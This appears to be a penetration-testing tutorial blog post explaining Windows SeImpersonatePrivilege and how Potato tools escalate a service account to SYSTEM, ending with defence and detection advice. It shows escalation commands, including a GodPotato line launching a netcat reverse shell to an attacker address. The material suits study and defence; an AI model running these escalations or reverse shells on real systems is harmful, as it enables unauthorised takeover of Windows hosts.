---
layout: post
title:  "SeImpersonatePrivilege to SYSTEM"
description: "What a Windows access token is, why service accounts hold SeImpersonatePrivilege, and how the Potato family abuses it to become SYSTEM."
date:   2026-03-17 09:00:00 +0000
categories: tutorials
tags: [privilege escalation, windows, oscp]
---

If you land a shell as a Windows **service account** — an IIS application pool, a MSSQL service, a scheduled task account — the first thing to check is `whoami /priv`. When you see **SeImpersonatePrivilege** enabled, you are almost certainly one short step from SYSTEM. This explains what that privilege is, why these accounts have it, and how the "Potato" exploits turn it into a full compromise. Authorised systems only.

## Tokens, in one minute

Every Windows process carries an **access token**: a kernel object that says who the process is (its user and group SIDs) and what it may do (its privileges). When a process wants to act *as another identity* — the way a server handles a request on behalf of a connecting client — it asks for that client's token and **impersonates** it, running the work with the client's identity instead of its own.

That is a completely normal, necessary mechanism. A web server or database must serve many users, so it is designed to receive a user's token and act as them for the duration of a request. The privilege that permits it is **SeImpersonatePrivilege**: "may impersonate a client after authentication."

```
C:\> whoami /priv
Privilege Name                Description                    State
============================= ============================== =======
SeImpersonatePrivilege        Impersonate a client after ... Enabled
```

Service accounts hold it by design (`LOCAL SERVICE`, `NETWORK SERVICE`, `IIS APPPOOL\*`, MSSQL accounts). The accounts are deliberately *not* administrators — the idea is that even if the web app is popped, the attacker is only the low-privileged pool account. SeImpersonate is what breaks that assumption.

## The abuse, in principle

The exploit chain is always the same shape:

1. **Coerce a SYSTEM process to authenticate to you.** Windows has several components that will happily connect and authenticate as SYSTEM if you nudge them — the RPC/DCOM activation service, the print spooler, and others.
2. **Catch that authentication** on a local endpoint you control.
3. **Impersonate the SYSTEM token** you just received — which you are allowed to do, because you hold SeImpersonatePrivilege.
4. **Run your command** with that token. You are now SYSTEM.

You are not exploiting a memory bug; you are using impersonation exactly as designed, against a victim you tricked into authenticating. That is why it is so reliable across patch levels — the privilege is working as intended.

## The Potato family

Each "Potato" automates a different coercion method. You pick the one that matches the target's Windows version and what is reachable:

- **PrintSpoofer** — coerces the **Print Spooler** service. Clean and reliable on Windows 10 / Server 2016–2019 where the spooler runs.
- **RoguePotato** — uses DCOM/RPC via an external OXID resolver; the successor to the older JuicyPotato on newer builds.
- **GodPotato** — DCOM-based, works across a very wide range including Server 2012–2022, and is the usual first choice today.
- **JuicyPotato** — the original DCOM method; works on older systems (pre-1809) but blocked on current ones.

Usage is a one-liner. PrintSpoofer, launching an interactive SYSTEM shell:

```
C:\> PrintSpoofer.exe -i -c cmd.exe
[+] Found privilege: SeImpersonatePrivilege
[+] Impersonated user: NT AUTHORITY\SYSTEM

C:\> whoami
nt authority\system
```

GodPotato, running a single command (here, a reverse shell back to you):

```
C:\> GodPotato.exe -cmd "C:\Temp\nc.exe 10.10.14.5 443 -e cmd.exe"
```

If one fails, try another — the only real question is which coercion path is open on that host. All of them need SeImpersonate (or the near-equivalent **SeAssignPrimaryTokenPrivilege**); without it, there is nothing to abuse, and the tools will say so.

## When you will see this

This is the standard escalation after exploiting a web application or database on Windows:

- **Web shells / RCE in IIS** land you as `IIS APPPOOL\<name>` or `NETWORK SERVICE` — both hold SeImpersonate.
- **MSSQL** via `xp_cmdshell` runs as the SQL service account, which holds it.
- Many **scheduled tasks and Windows services** run under service accounts with the privilege.

So the muscle memory is: get a shell → `whoami /priv` → if SeImpersonate is enabled, drop a Potato and you are SYSTEM. It is often faster than hunting for an [unquoted service path](/posts/unquoted-service-paths/) or a misconfiguration.

## Why it is hard to "fix"

You cannot simply strip SeImpersonate from service accounts — they need it to function. The defence is depth, not removal:

- **Patch and disable the Print Spooler** where it is not needed (this also kills a lot of other abuse).
- **Keep service accounts off systems that matter**, and use **gMSA** / virtual accounts with minimal reach, so SYSTEM on one box is not SYSTEM everywhere.
- **Monitor for the behaviour**: a low-privileged service account spawning a SYSTEM-level `cmd.exe`/`powershell.exe`, or named-pipe impersonation hitting a process it never normally would, is the thing to alert on.
- **Watch for the tools** — PrintSpoofer, GodPotato and friends have well-known signatures and named pipes, so EDR catches the off-the-shelf binaries; recompiled variants need the behavioural rule above.

The honest framing for a report: this is not a single patchable vulnerability but a design property of Windows service accounts, so the recommendation is architectural — reduce where these accounts run and what they can reach, and detect the impersonation-to-SYSTEM pattern.

## What defenders see

Process-creation events where a service account is the parent of a SYSTEM process, the creation of the specific named pipes these tools use, and spooler or DCOM activity immediately before a privilege jump. The combination of `whoami /priv` enumeration followed by a new SYSTEM process within seconds is a high-fidelity sequence worth a detection rule.
